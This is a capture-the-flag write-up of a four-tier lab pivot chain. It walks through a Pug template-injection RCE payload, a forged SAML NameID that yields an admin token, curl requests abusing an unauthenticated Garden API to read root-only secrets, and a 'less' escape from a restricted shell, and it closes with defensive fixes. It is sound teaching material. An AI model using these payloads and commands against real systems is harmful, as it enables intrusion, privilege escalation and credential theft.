# Human Advantage — Pug SSTI, a forged SAML NameID, and an unauthenticated Garden API

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Human Advantage |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 1230 pts |
| **Target** | `10.2.5.24:2222` — SSH operations toolbox |
| **Flags** | 5 flags — `FLAG{ak9PL3Srk8t08pHIfbENreSFn0QOuhnP}`<br>`FLAG{mrd_svc_pmEM98gG3rMx4piSwxaj0ibw3IvYWLTMmbFWpvGO}`<br>`FLAG{CADUCEUS-TWIN-SERPENTS-UNCOILED}`<br>`FLAG{70be6e5067cfb89ba4cfa3ca65739731ed17bb8e}`<br>`FLAG{CADUCEUS-HERALDS-SILVER-TONGUE}` |

**Print edition:** [`pdf/human-advantage.pdf`](../pdf/human-advantage.pdf)


## TL;DR

Meridian Risk Intelligence runs a four-tier estate behind a single toolbox. Each tier hands over the next — a private key in a web user's home, a deploy-key path in a log, a root-only Concourse secret readable through the CI worker's unauthenticated Garden API, and finally a `less` GTFOBins escape out of a restricted shell. The theme is decoys: several plausible leads (an empty `deploy_keys` directory, an InfluxDB-backed PostgreSQL "readonly" dead-end, a 500-ing SSO metadata endpoint) are manufactured progress and have to be abandoned on judgement — the whole test is telling a real path from a planted one.

## The brief

> The Broadcaster's final offensive adapts without pause, and Korivo, the AI that picks targets and retunes attacks, has started seeding false trails to waste the taskforce's time. This is where the machine's scale and certainty meet something it cannot fake: human judgement. Meridian Risk Intelligence PLC, a UK regulatory-intelligence firm riding inside The Broadcaster's Relay, is where those decoys are deliberate, dead-ends planted to look like progress, so that telling a real path from a manufactured one is the whole test.
>
> You have been given authenticated access to the operations toolbox host in Meridian's DMZ, and nothing else: no network map, no service inventory, and no credentials beyond your toolbox login. Meridian's internal estate is four isolated network tiers, DMZ to application to data to restricted; the restricted tier holds a campaign access identifier used to authenticate to client reporting APIs. Pivot progressively inward, recognise and abandon the planted dead-ends on judgement alone, and recover the exact contents of that identifier from the restricted vault server as the crown flag.

**Flag format:** `FLAG{...}` · **Skills:** Database Exploitation, Network Exploitation

## What we were looking at

| Item | Detail |
|---|---|
| Target | `ssh operator@10.2.5.24 -p 2222` (operations toolbox), password `MeridianOps1!` |
| Service | Four-tier estate: DMZ `10.10.0.0/24` → app `10.10.1.0/24` → data `10.10.2.0/24` → restricted `10.10.3.0/24` |
| Supplied artefacts | `/opt/tools` (nmap, chisel, proxychains4, fly, python3 + lxml/xmlsec1, jq, curl, ssh); no internet |
| Credentials | `jharris:Staff2024#`; `nodeapp` API token; `appuser` SSH key; `celery` key; `vault_deploy` key |

Meridian's restricted tier holds the campaign access identifier used to authenticate to client reporting APIs. Every tier is a credential deliberately left on the previous one, and every decoy is a dead-end that looks like progress. The toolbox ships a pre-staged toolset under `/opt/tools` (nmap, chisel, proxychains4, fly, python3 with lxml/xmlsec1, jq) and has no internet — so every hop is made from inside the estate with what is already there.

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| DMZ | portal `10.10.0.20:22,3000` | toolbox can only reach this tier | onboarding induction → `jharris` login; GraphQL → flag 1; Pug SSTI → `nodeapp` key |
| Application | `10.10.1.10:8000` | reached via `nodeapp` key | SAML NameID injection → admin JWT → flag 2 + LFI |
| Data | cicd-server `10.10.2.30`; db-server `10.10.2.20` | reached from app | Garden API → Concourse token → flag 4 + vault key; InfluxDB → flag 3 |
| Restricted | vault `10.10.3.20` | reached from data | rbash → `sudo system-report` → `less` escape → crown flag |


### Chain at a glance

```text
 [1] DMZ portal 10.10.0.20:3000   onboarding induction → jharris / Staff2024#
      │  GraphQL: users { privateNotes }  →  nodeapp private_notes
      ├─▶ CADUCEUS_1  FLAG{mrd_svc_pmEM98gG3rMx4piSwxaj0ibw3IvYWLTMmbFWpvGO}
      │  Pug SSTI → nodeapp SSH key
      ▼
 [2] Application 10.10.1.10:8000   SAML NameID injection → admin JWT → LFI
      ├─▶ CADUCEUS_2  FLAG{CADUCEUS-TWIN-SERPENTS-UNCOILED}
      ▼
 [3] Data  db-server 10.10.2.20   InfluxDB deployment_metrics tag
      ├─▶ CADUCEUS_3  FLAG{70be6e5067cfb89ba4cfa3ca65739731ed17bb8e}
      │  cicd-server 10.10.2.30   Garden API → Concourse token → vault key
      ├─▶ CADUCEUS_4  FLAG{CADUCEUS-HERALDS-SILVER-TONGUE}
      ▼
 [4] Restricted vault 10.10.3.20   rbash → sudo system-report → less → !sh
      └─▶ CADUCEUS_5  FLAG{ak9PL3Srk8t08pHIfbENreSFn0QOuhnP}  (sha256 matches /opt/verifier)
```

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{mrd_svc_pmEM98gG3rMx4piSwxaj0ibw3IvYWLTMmbFWpvGO}` | CADUCEUS_1 | DMZ portal — `nodeapp` `private_notes` via GraphQL |
| `FLAG{CADUCEUS-TWIN-SERPENTS-UNCOILED}` | CADUCEUS_2 | app tier — `/opt/meridian/private/flag2.txt` via admin campaign-token endpoint |
| `FLAG{70be6e5067cfb89ba4cfa3ca65739731ed17bb8e}` | CADUCEUS_3 | db-server — InfluxDB `deployment_metrics` series tag |
| `FLAG{CADUCEUS-HERALDS-SILVER-TONGUE}` | CADUCEUS_4 | cicd-server — Concourse `vault-deploy` pipeline `DEPLOY_NOTE` |
| `FLAG{ak9PL3Srk8t08pHIfbENreSFn0QOuhnP}` | CADUCEUS_5 (crown) | restricted vault — `/root/CADUCEUS_CAMPAIGN_ID.txt` |

Crown verification: `sha256sum` of flag 5 equals `/opt/verifier/flag5.sha256`.

## Reconnaissance

1. Read the toolbox before the network. `/opt/ctf/lib/ctf-lib.sh` documents the egress model (loopback + docker DNS + the whole `10.10.0.0/16` + established only), and `/opt/verifier/flag5.sha256` gives the exact hash of the crown flag — so every later value can be *verified* rather than assumed.

2. A `/24` sweep found one service host (`10.10.0.20:22,3000`); the toolbox could not reach the lower tiers directly. The Express portal sits behind nginx, and `robots.txt` advertises `/.well-known/`, `/help/`, `/api/v1/fetch`, `/graphql`.

**Read:** the fetch endpoint is a localhost-only proxy that exists to reach `/.well-known/security.txt` through 127.0.0.1:3000 — that RFC 9116 file names the onboarding page that publishes the induction password.

## The investigation

**Flag 1 was an authorization bug, not a crypto one.** `security.txt` → `/help/staff-onboarding` publishes the password construction (`Staff` + `2024` + `#`) and the username convention (first initial + surname), so `jharris:Staff2024#` logs in. GraphQL introspection exposed `users` and `privateNotes`; any authenticated staff session can read *every* user row, and the `nodeapp` service account carries its API token in `private_notes` → flag 1.

**Portal → shell → the application tier.** The `renderReport` mutation passes the caller's `template` straight to `pug.render` — `p= global.process.mainModule.require('child_process').execSync('id')` is code execution as `nodeapp`. The payoff was not on this host: `/home/nodeapp/.ssh/id_rsa` is the same key the application tier authorises.

**Tier 2 — the SAML verifier reads identity from the wrong node.** The FastAPI app exposes a self-IdP; `settings` has `wantAssertionsSigned: False`, but the ACS handler extracts identity with `root.find(".//saml:NameID")` — **first NameID in document order** — while python3-saml only validates the signed Assertion. Injecting an unsigned, Response-level `<saml:NameID>admin@meridian.internal</saml:NameID>` before the signed assertion makes the validator happy while the route issues an **admin** JWT → flag 2.

**Tier 3 host A — the CI worker's Garden API is the whole ballgame.** The Concourse worker's Garden (Guardian) API on `127.0.0.1:7777` has **no authentication** and runs as root. With `RootFSPath:"/"`, the "container" is the host filesystem, so root-only files land in `/tmp` readable by `appuser`.

**Flag 3 — the deploy log names the key.** An app-tier audit file readable through the admin LFI (`/var/log/meridian/deploy.log`) contains the deploy-key path; the same LFI reads `/home/deploy_keys/celery_db.pem`, which logs in as `celery@10.10.2.20`. On the db-server the PostgreSQL instance is a dead end; the real prize is InfluxDB 1.8 on `127.0.0.1:8086` with `auth_enabled=false`, which writes the Concourse API token into a *tag*.

**Tier 2 — the self-IdP gave us a genuinely signed assertion to wrap.** `/api/v2/sso/test` returns an IdP-signed assertion for `test@meridian.internal`, which gave us a valid signature to build around. The misconfiguration was two-fold: `wantAssertionsSigned: False` lowered the bar (python3-saml still wants *a* signature node), and the ACS resolved identity from the first `<saml:NameID>` in document order rather than from the signed Assertion's Subject. That divergence — the validator reads the signed node while the route reads the first node — is the whole XSW (XML Signature Wrapping) flaw, and an unsigned Response-level NameID injected before the signed assertion is exactly what exploits it.

**Decoys abandoned at tier 2.** `/api/v2/sso/metadata` 500s by design; `/home/deploy_keys` exists (0700 apisvc) but is **empty** — a 20,000-word filename brute through the LFI returned only `.`; the external-URL branch of `/api/v1/fetch` is a dead end. Each of these looked like progress and wasn't. The real key path (`/home/deploy_keys/celery_db.pem`) was only reachable because the admin log-viewer takes an absolute path, and it was *named* by a log file one tier earlier — the decoys were distractions planted precisely where the genuine lead was a single line of text.

**Tier 1 — the portal hid its own onboarding.** The fetch endpoint is a localhost-*only* proxy (`parsed.hostname ∈ {localhost,127.0.0.1,::1}`) that exists to reach `/.well-known/security.txt` through 127.0.0.1:3000. That RFC 9116 file named the policy page `/help/staff-onboarding`, which published the induction password construction (`Staff` + `2024` + `#`) and the username convention (first initial + surname) — so `jharris:Staff2024#` logged in, and the MRD-1042 note confirmed the rotation was unshipped. The GraphQL login resolver also leaked an existence oracle by stack line (`resolvers.js:58` = "user not found", `:60` = "bad password"), which proved only `admin` exists.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| `/api/v2/sso/metadata` | 500s | a manufactured dead-end, not a path |
| `/home/deploy_keys` (0700 apisvc) | **empty** after a 20k-word filename brute | the directory is planted progress; the real key path is in a log |
| PostgreSQL `readonly_user` via `.pgpass` | grants nothing interesting | the DB itself is the decoy; InfluxDB is the target |
| External-URL branch of `/api/v1/fetch` | dead end by design | the localhost-only proxy has no SSRF value |

### Where we got stuck

The restricted-vault login was the slowest hop for a subtle reason: we keyed success on `id` output, and our first sweep marked it "denied". But the login as `deploy` had been succeeding all along — the account lands in a restricted bash whose `PATH` is only `/usr/local/bin`, so `id` isn't on `PATH`. **Do not equate "no `uid=` in the output" with "login failed."** The shell was already there; we just couldn't see it yet.

## The breakthrough

The Concourse worker's Garden API is unauthenticated and root, and it accepts `RootFSPath:"/"`. That one fact collapsed the whole data tier: a root-only Concourse token and a private SSH key that the design assumed were unreachable become reachable by spawning a "container" whose root is the host filesystem.

## Exploitation

```bash
# Tier 1 — onboarding induction, then GraphQL
curl -s http://10.10.0.20:3000/.well-known/security.txt          # -> /help/staff-onboarding
# jharris:Staff2024#  ->  GraphQL { users { username privateNotes } }  -> FLAG 1

# Portal RCE (Pug SSTI) then pivot with the key in the web user's home
ssh -i nodeapp_id_rsa appuser@10.10.1.10

# Tier 2 — unsigned NameID injection in the SAML Response
# <samlp:Extensions><saml:Subject><saml:NameID>admin@meridian.internal</saml:NameID></saml:Subject></samlp:Extensions>
curl -s -XPOST http://10.10.1.10:8000/api/v2/sso/acs --data-urlencode "SAMLResponse=$B64"
curl -s -H "Authorization: Bearer ***" http://10.10.1.10:8000/api/v1/admin/campaign-token   # FLAG 2

# Tier 3 host A — Garden API -> root-only Concourse secrets
curl -s -XPOST http://127.0.0.1:7777/containers -d '{"Handle":"g5","RootFSPath":"/","BindMounts":[],"Privileged":true,"Network":""}'
curl -s -XPOST http://127.0.0.1:7777/containers/g5/processes -d '{"ID":"x","Path":"/bin/sh","Args":["-c","cp /etc/concourse/concourse_token /tmp/t1; chmod 644 /tmp/t1"],"Env":["PATH=/bin:/usr/bin"],"Dir":"/"}'
./fly -t ci login -c http://127.0.0.1:8080 -u meridian -p "$(cat /tmp/t1)"
./fly -t ci get-pipeline -p vault-deploy        # FLAG 4 + VAULT_DEPLOY_SSH_KEY

# Flag 3 — key path leaked in an app-tier audit log, then unauthenticated InfluxDB
ssh -i celery_db.pem celery@10.10.2.20
curl -s -G http://127.0.0.1:8086/query --data-urlencode "q=SHOW SERIES" --data-urlencode "db=deployment_metrics"
# pipeline_runs,concourse_api_token=FLAG{70be6e...},pipeline=vault-deploy

# Crown — restricted shell -> root via less
ssh -i vault_deploy deploy@10.10.3.20            # rbash, PATH=/usr/local/bin
sudo system-report                               # ends in: less /var/log/system-report.log
# at the less prompt:  !cat /root/CADUCEUS_CAMPAIGN_ID.txt
```

## Capturing the flag

```text
!cat /root/CADUCEUS_CAMPAIGN_ID.txt
FLAG{ak9PL3Srk8t08pHIfbENreSFn0QOuhnP}
```

Validation: `sha256sum` of the recovered value matched `/opt/verifier/flag5.sha256` exactly — the toolbox's own hash of the crown flag, so the value was verified rather than assumed.

## How we solved it — reasoning

Every hop is a **credential deliberately left on the previous tier**, and the strength of the next tier's boundary is irrelevant if its trust anchor is reusable: the portal web-user's home holds the application-tier SSH key (`nodeapp` → `appuser`); the application's log file names the data-tier deploy-key path (`celery_db.pem`), found only because the admin-only `log-viewer` takes an absolute path (LFI); the CI worker's unauthenticated Garden API (`127.0.0.1:7777`, root, `RootFSPath:"/"`) exposes the root-only Concourse token that the "fly-only" design assumed was unreachable; and a staged `system-report` + `less` escapes the restricted shell.

The SAML hop is the most instructive. python3-saml only validates the *signed* Assertion, but the ACS handler extracts identity with `root.find(".//saml:NameID")` — the **first** NameID in document order. Injecting an unsigned, Response-level `<saml:NameID>admin@meridian.internal</saml:NameID>` before the signed assertion keeps the validator happy (one valid signature) while the route issues an admin JWT. The judgement lesson cuts both ways: an empty `deploy_keys` directory and a 500-ing SSO metadata endpoint were manufactured progress, while the real path sat in a log one tier earlier — and "no `id` on `PATH`" was misread as "login denied" when the restricted shell had actually succeeded.

## Traps and gotchas

- **"No `uid=` in the output" is not "login failed."** The restricted shell has no `id` on `PATH`; the login had already succeeded.
- **The SSO metadata endpoint 500s by design** — a decoy, not a broken config.
- **`/home/deploy_keys` is empty** — a 20k-word filename brute returned only `.`; the real key path is named in a log.
- **InfluxDB, not PostgreSQL, holds flag 3** — `SHOW SERIES` on `deployment_metrics` prints the token in a series tag.
- **The Garden API needs `RootFSPath:"/"`** — without it the "container" is an empty rootfs, not the host filesystem; that one field is the difference between a sandbox and a root read.
- **`wantAssertionsSigned: False` does not mean "no signature"** — python3-saml still requires *a* signature node, which is exactly what makes the document-order NameID injection viable.
- **The InfluxDB *tag*, not the measurement, carries the token** — `SHOW SERIES` (not `SELECT`) prints the series key where `concourse_api_token=<token>` sits.
- **`fly login` takes the Concourse API token as its password** — `-u meridian -p "$(cat /tmp/t1)"` authenticates with the token the Garden API copied out of root-only storage.

## Defending against this

- **Authenticate the Garden/Guardian API and never allow `RootFSPath:"/"` or privileged containers from unauthenticated callers.** One unauthenticated POST was enough to read every root-only Concourse secret.
- **Fix the SAML ACS to resolve identity from the *signed* Assertion's Subject**, not the first `NameID` in document order — the injection worked because the validator and the route read different nodes.
- **Don't publish onboarding or password-construction guidance in a reachable `security.txt`.** Use per-user onboarding tokens instead of a public induction formula.
- **Bind Pug templates as data, never render caller-controlled template strings.** The `renderReport` mutation passed `template` straight to `pug.render`.
- **Enable InfluxDB auth and stop writing secrets into series tags.** An unauth `SHOW SERIES` leaked the Concourse API token in a tag value.

## Appendix — hop summary

```text
security.txt -> /help/staff-onboarding -> jharris:Staff2024# -> GraphQL -> flag 1
Pug SSTI -> nodeapp shell -> id_rsa -> appuser@10.10.1.10
SAML NameID injection -> admin JWT -> flag 2 + LFI
Garden API (RootFSPath:/) -> Concourse token -> fly get-pipeline -> flag 4 + vault key
LFI deploy.log -> celery_db.pem -> InfluxDB SHOW SERIES -> flag 3
vault_deploy key -> rbash -> sudo system-report -> less !sh -> crown flag
```

## Tags

`pivoting`, `ssti`, `pug`, `graphql`, `saml`, `xsw`, `nameid-injection`, `lfi`, `concourse`, `garden`, `guardian`, `rootfs-escape`, `influxdb`, `gtfobins`, `rbash-escape`, `decoys`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance (10.2.5.24), which expired at the end of the event; transcripts are the ones captured during the solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
